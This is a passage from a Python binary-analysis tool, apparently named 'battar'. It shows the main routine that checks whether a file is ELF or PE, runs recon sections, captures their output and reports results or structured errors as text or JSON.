        sys.exit(1)

    sections = set(args.section) if args.section else set(ALL_SECTIONS)

    real_stdout = sys.stdout
    anim = _CuttingAnimation(os.path.basename(path), real_stream=real_stdout)
    exit_code = None

    # A real (tempfile-backed) stream, not io.StringIO — pwntools needs a
    # genuine file descriptor (.fileno()) for some of its terminal setup.
    tmp = tempfile.TemporaryFile(mode="w+", encoding="utf-8")
    captured = ""
    summary = {}

    if not args.json:
        anim.start()
    try:
        with contextlib.redirect_stdout(tmp):
            print(f"{C.BOLD}{C.YELLOW}battar — {os.path.basename(path)}{C.RESET}")

            get_file_info(path)

            ftype = detect_filetype(path)
            if ftype == "ELF":
                analyze_elf(path, sections, args, summary)
            elif ftype == "PE":
                analyze_pe(path, sections, args, summary)
            else:
                msg = "unsupported format — only ELF and PE (exe) are supported"
                print(f"{C.RED}[!] Unsupported format — this tool only supports ELF and PE (exe).{C.RESET}")
                raise UnsupportedFormatError(msg)

            show_summary(summary)
            print(f"\n{C.GREEN}[+] Recon completed.{C.RESET}\n")
    except UnsupportedFormatError as e:
        exit_code = 1
        error = {"error": str(e), "error_type": "unsupported_format", "error_code": "UNSUPPORTED_FORMAT"}
    except MalformedBinaryError as e:
        exit_code = 1
        error = {"error": str(e), "error_type": "malformed_binary", "error_code": "MALFORMED_BINARY"}
    except MissingDependencyError as e:
        exit_code = 1
        error = {"error": str(e), "error_type": "missing_dependency", "error_code": "MISSING_DEPENDENCY"}
    except BattaRError as e:
        exit_code = 1
        error = {"error": str(e), "error_type": "analysis_failed", "error_code": type(e).__name__}
    except SystemExit as e:
        # argparse uses SystemExit(2) before this point; anything here keeps its code,
        # but is no longer re-labelled "unsupported format".
        exit_code = e.code
        error = {"error": f"analysis aborted (exit {e.code})", "error_type": "system_exit", "error_code": "SYSTEM_EXIT"}
    except Exception as e:  # noqa: BLE001 - never silently swallow; surface as structured error
        exit_code = 1
        error = {"error": str(e), "error_type": "internal_error", "error_code": type(e).__name__}
    finally:
        try:
            tmp.seek(0)
            captured = tmp.read()
        except Exception:
            pass
        tmp.close()
        anim.stop()

    if args.json:
        if exit_code:
            print(json.dumps(error, indent=2))
        else:
            print(json.dumps(build_json_report(path, summary), indent=2))
    else:
        real_stdout.write(captured)
        real_stdout.flush()

    if exit_code:
        sys.exit(exit_code)


if __name__ == "__main__":
    main()
